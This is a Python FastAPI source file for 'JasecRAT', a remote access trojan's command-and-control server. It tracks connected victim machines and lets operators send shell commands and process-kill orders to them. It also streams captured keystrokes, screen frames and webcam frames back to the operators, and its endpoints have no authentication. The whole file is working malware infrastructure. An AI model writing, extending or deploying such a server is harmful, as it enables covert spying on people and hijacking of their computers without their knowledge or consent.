from fastapi import FastAPI, WebSocket, WebSocketDisconnect, Depends, HTTPException
from fastapi.middleware.cors import CORSMiddleware
from sqlalchemy.orm import Session
import uuid
import json
import asyncio
from typing import Dict, List
import logging
import datetime

from .database import SessionLocal, engine, Base
from . import models, schemas
from .dependencies import get_db

# Create tables
Base.metadata.create_all(bind=engine)

app = FastAPI(title="JasecRAT ", version="1.0")

app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)

# Enhanced Connection Manager with real-time support
class ConnectionManager:
    def __init__(self):
        self.active_connections: Dict[str, WebSocket] = {}
        self.admin_connections: Dict[str, WebSocket] = {}
        self.client_metadata: Dict[str, dict] = {}

    async def connect_client(self, websocket: WebSocket, client_id: str, org_id: str):
        await websocket.accept()
        self.active_connections[client_id] = websocket
        self.client_metadata[client_id] = {
            "org_id": org_id,
            "connected_at": datetime.datetime.utcnow(),
            "status": "online"
        }
        logging.info(f"Client {client_id} connected")

    async def connect_admin(self, websocket: WebSocket, admin_id: str, org_id: str):
        await websocket.accept()
        self.admin_connections[admin_id] = websocket

        # Send current client list to admin from database
        db = SessionLocal()
        try:
            clients = db.query(models.ClientSession).filter(
                models.ClientSession.organization_id == org_id,
                models.ClientSession.is_online == True
            ).all()

            for client in clients:
                try:
                    await websocket.send_json({
                        "type": "client_connected",
                        "client_id": client.client_id,
                        "hostname": client.hostname,
                        "platform": client.platform
                    })
                except:
                    continue
        finally:
            db.close()

        logging.info(f"Admin {admin_id} connected for org {org_id}")

    def disconnect_client(self, client_id: str):
        if client_id in self.active_connections:
            del self.active_connections[client_id]

        # Update database to mark client as offline
        db = SessionLocal()
        try:
            client_session = db.query(models.ClientSession).filter(
                models.ClientSession.client_id == client_id
            ).first()

            if client_session:
                client_session.is_online = False
                db.commit()
        finally:
            db.close()

        logging.info(f"Client {client_id} disconnected and marked offline")

    async def send_to_client(self, client_id: str, message: dict):
        """
        Send a command payload directly to client.
        The `message` argument should be the command dict the client expects,
        e.g. {"type": "shell", "command": "dir", "command_id": "..."}
        """
        if client_id in self.active_connections:
            try:
                await self.active_connections[client_id].send_json(message)
            except Exception as e:
                logging.error(f"Error sending to client {client_id}: {e}")
                self.disconnect_client(client_id)

    async def broadcast_to_admins(self, org_id: str, message: dict):
        disconnected = []
        for admin_id, websocket in self.admin_connections.items():
            try:
                await websocket.send_json(message)
            except:
                disconnected.append(admin_id)
        for admin_id in disconnected:
            del self.admin_connections[admin_id]

    async def broadcast_realtime_data(self, org_id: str, client_id: str, data: dict):
        """Broadcast real-time data to admins"""
        message = {
            "type": f"realtime_{data['type']}",
            "client_id": client_id,
            "data": data["data"],
            "timestamp": data.get("timestamp")
        }
        await self.broadcast_to_admins(org_id, message)

manager = ConnectionManager()

# WebSocket endpoints
@app.websocket("/ws/client/{client_id}/{org_id}")
async def client_websocket(websocket: WebSocket, client_id: str, org_id: str):
    await manager.connect_client(websocket, client_id, org_id)

    try:
        # Wait for initial data from client
        initial_data = await websocket.receive_json()

        # Extract hostname and platform from initial data
        hostname = initial_data.get('data', {}).get('platform', {}).get('hostname', 'Unknown')
        platform_system = initial_data.get('data', {}).get('platform', {}).get('system', 'Unknown')

        # Update database with client info
        db = SessionLocal()
        try:
            existing_session = db.query(models.ClientSession).filter(
                models.ClientSession.client_id == client_id
            ).first()

            if existing_session:
                existing_session.hostname = hostname
                existing_session.platform = platform_system
                existing_session.is_online = True
                existing_session.last_heartbeat = datetime.datetime.utcnow()
            else:
                db_session = models.ClientSession(
                    client_id=client_id,
                    organization_id=org_id,
                    hostname=hostname,
                    platform=platform_system,
                    is_online=True
                )
                db.add(db_session)

            db.commit()
        finally:
            db.close()

        # Broadcast to admins
        await manager.broadcast_to_admins(org_id, {
            "type": "client_connected",
            "client_id": client_id,
            "hostname": hostname,
            "platform": platform_system
        })

        # Listen for messages
        try:
            while True:
                data = await websocket.receive_json()

                # Handle real-time data separately
                if data.get('type') in ['keystroke_update', 'screen_frame', 'webcam_frame', 'realtime_shell_output']:
                    await manager.broadcast_realtime_data(org_id, client_id, data)
                else:
                    # Update heartbeat for regular messages
                    db = SessionLocal()
                    try:
                        client_session = db.query(models.ClientSession).filter(
                            models.ClientSession.client_id == client_id
                        ).first()
                        if client_session:
                            client_session.last_heartbeat = datetime.datetime.utcnow()
                            db.commit()
                    finally:
                        db.close()

                    await manager.broadcast_to_admins(org_id, {
                        "type": "client_message",
                        "client_id": client_id,
                        "data": data
                    })
        except WebSocketDisconnect:
            manager.disconnect_client(client_id)
            await manager.broadcast_to_admins(org_id, {
                "type": "client_disconnected",
                "client_id": client_id
            })
    except Exception as e:
        logging.error(f"Client connection error: {e}")
        manager.disconnect_client(client_id)

@app.websocket("/ws/admin/{admin_id}/{org_id}")
async def admin_websocket(websocket: WebSocket, admin_id: str, org_id: str):
    await manager.connect_admin(websocket, admin_id, org_id)
    try:
        while True:
            data = await websocket.receive_json()
            print(f"📨 Received command from admin: {data}")  # Debug log
            
            if "client_id" in data and "type" in data:
                # Forward the command directly to the client
                command_to_send = {
                    "type": data["type"],
                    "command_id": data.get("command_id", "unknown")
                }
                
                # Add additional parameters for specific commands
                if data["type"] in ["shell", "kill_process"]:
                    command_to_send.update({k: v for k, v in data.items() if k not in ["client_id", "type", "command_id"]})
                
                print(f"📤 Forwarding to client {data['client_id']}: {command_to_send}")  # Debug log
                await manager.send_to_client(data["client_id"], command_to_send)
            else:
                print(f"❌ Invalid command format: {data}")
                
    except WebSocketDisconnect:
        if admin_id in manager.admin_connections:
            del manager.admin_connections[admin_id]
        print(f"🔌 Admin {admin_id} disconnected")
    except Exception as e:
        print(f"❌ Admin WebSocket error: {e}")
        if admin_id in manager.admin_connections:
            del manager.admin_connections[admin_id]

# REST API endpoints
@app.post("/api/organizations/", response_model=schemas.OrganizationResponse)
async def create_organization(org: schemas.OrganizationCreate, db: Session = Depends(get_db)):
    db_org = models.Organization(
        name=org.name,
        api_key=str(uuid.uuid4()),
        contact_email=org.contact_email
    )
    db.add(db_org)
    db.commit()
    db.refresh(db_org)
    return db_org

@app.get("/api/organizations/{org_id}/clients")
async def get_organization_clients(org_id: str, db: Session = Depends(get_db)):
    clients = db.query(models.ClientSession).filter(
        models.ClientSession.organization_id == org_id,
        models.ClientSession.is_online == True
    ).all()

    return [{
        "id": client.client_id,
        "client_id": client.client_id,
        "hostname": client.hostname,
        "platform": client.platform,
        "connected_at": client.connected_at,
        "is_online": client.is_online
    } for client in clients]

@app.get("/")
async def root():
    return {"message": "JasecRATAPI", "status": "running"}

@app.get("/health")
async def health_check():
    db = SessionLocal()
    online_clients = db.query(models.ClientSession).filter(models.ClientSession.is_online == True).count()
    db.close()
    return {"status": "healthy", "clients_online": online_clients}

if __name__ == "__main__":
    import uvicorn
    uvicorn.run("main:app", host="0.0.0.0", port=8080, reload=True)
